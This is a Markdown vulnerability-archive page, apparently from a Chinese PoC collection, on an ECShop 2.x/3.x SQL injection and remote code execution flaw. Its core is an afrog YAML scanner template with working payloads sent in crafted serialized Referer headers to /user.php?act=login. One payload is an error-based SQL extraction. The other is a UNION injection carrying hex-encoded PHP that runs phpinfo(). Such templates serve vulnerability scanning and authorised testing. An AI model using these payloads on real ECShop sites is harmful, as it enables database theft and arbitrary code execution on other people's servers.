---
title: 'ecshop-2x-sql-inject: ECShop 2.x/3.x SQL 注入/远程代码执行'
cve: ''
severity: 高危
type: ''
vendor: shopex
product: ECShop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecshop-2x-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/oacD4prGdD0IWl1jeWt27z4xc-QvbRZ0Zawu419bxh5PWOwqhwLt_Q6Nv-Dfi6PQYGhI5Q33-XDuljCSWpmD6UoldxPHFvBQaf5IJ_oLwDpcPSvLUSyTfFs6vg
references:
- https://zhuanlan.zhihu.com/p/3839035914
- http://joker-vip.github.io/2021/07/15/ECShop%202.x3.x%20SQL%E6%B3%A8%E5%85%A5%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://github.com/ADummmy/vulhub_Writeup/blob/main/ECshop_SQL_RCE.md
- https://www.cnblogs.com/backlion/p/9642191.html
- https://www.secrss.com/articles/4965
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/ECShop-2.x3.x-SQL%E6%B3%A8%E5%85%A5%E4%BB%BB%E6%84%8F%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/news/310292
- https://developer.baidu.com/article/details/2833483
- https://developer.aliyun.com/article/639000
- https://blog.csdn.net/qq_23003811/article/details/140526513
- https://zejunyang.github.io/2018/09/03/ECShop/
- https://woj.app/3843.html
- https://cloud.tencent.com/developer/article/2182731
- https://www.modb.pro/db/62906
- https://www.ikow.cn/ecshop-payload/
- https://blog.csdn.net/qq_44504968/article/details/108732737
- https://www.cnblogs.com/blankunbeaten/p/15005958.html
---

# ecshop-2x-sql-inject: ECShop 2.x/3.x SQL 注入/远程代码执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oacD4prGdD0IWl1jeWt27z4xc-QvbRZ0Zawu419bxh5PWOwqhwLt_Q6Nv-Dfi6PQYGhI5Q33-XDuljCSWpmD6UoldxPHFvBQaf5IJ_oLwDpcPSvLUSyTfFs6vg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ECShop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ECShop 2.x/3.x 存在 SQL 注入漏洞，攻击者可通过该漏洞获取数据库敏感信息，甚至执行任意代码。

## PoC

```yaml
id: ecshop-2x-sql-inject

info:
  name: ECShop 2.x/3.x SQL 注入/远程代码执行
  author: jijue
  severity: high
  verified: true
  description: |-
    ECShop 2.x/3.x 存在 SQL 注入漏洞，攻击者可通过该漏洞获取数据库敏感信息，甚至执行任意代码。
  tags: ecshop,sqli
  created: 2023/10/25

rules:
  r0:
    request:
      method: GET
      path: /user.php?act=login
      headers:
        Content-Type: application/x-www-form-urlencoded
        Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:72:"0,1 procedure analyse(extractvalue(rand(),concat(0x7e,version())),1)-- -";s:2:"id";i:1;}
    expression: (response.body.bcontains(b'XPATH syntax error:') &&
      response.body.bcontains(b'[error] =>') &&
      response.body.bcontains(b'[0] => Array') &&
      response.body.bcontains(b'MySQL server error report:Array')) ||
      (response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version'))
  r1:
    request:
      method: GET
      path: /user.php?act=login
      headers:
        Content-Type: application/x-www-form-urlencoded
        Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:107:"*/SELECT 1,0x2d312720554e494f4e2f2a,2,4,5,6,7,8,0x7b24617364275d3b706870696e666f0928293b2f2f7d787878,10-- -";s:2:"id";s:11:"-1' UNION/*";}554fcae493e564ee0dc75bdf2ebf94ca
    expression: (response.body.bcontains(b'XPATH syntax error:') &&
      response.body.bcontains(b'[error] =>') &&
      response.body.bcontains(b'[0] => Array') &&
      response.body.bcontains(b'MySQL server error report:Array')) ||
      (response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version'))
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_ecshop-2x-sql-inject-ecshop-2-x-3-x-sql-注入-远程代码执行.yaml`](../../pocs/2025/2025_ecshop-2x-sql-inject-ecshop-2-x-3-x-sql-注入-远程代码执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecshop-2x-sql-inject.yaml
- https://zhuanlan.zhihu.com/p/3839035914
- http://joker-vip.github.io/2021/07/15/ECShop%202.x3.x%20SQL%E6%B3%A8%E5%85%A5%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://github.com/ADummmy/vulhub_Writeup/blob/main/ECshop_SQL_RCE.md
- https://www.cnblogs.com/backlion/p/9642191.html
- https://www.secrss.com/articles/4965
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/ECShop-2.x3.x-SQL%E6%B3%A8%E5%85%A5%E4%BB%BB%E6%84%8F%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/news/310292
- https://developer.baidu.com/article/details/2833483
- https://developer.aliyun.com/article/639000
- https://blog.csdn.net/qq_23003811/article/details/140526513
- https://zejunyang.github.io/2018/09/03/ECShop/
- https://woj.app/3843.html
- https://cloud.tencent.com/developer/article/2182731
- https://www.modb.pro/db/62906
- https://www.ikow.cn/ecshop-payload/
- https://blog.csdn.net/qq_44504968/article/details/108732737
- https://www.cnblogs.com/blankunbeaten/p/15005958.html
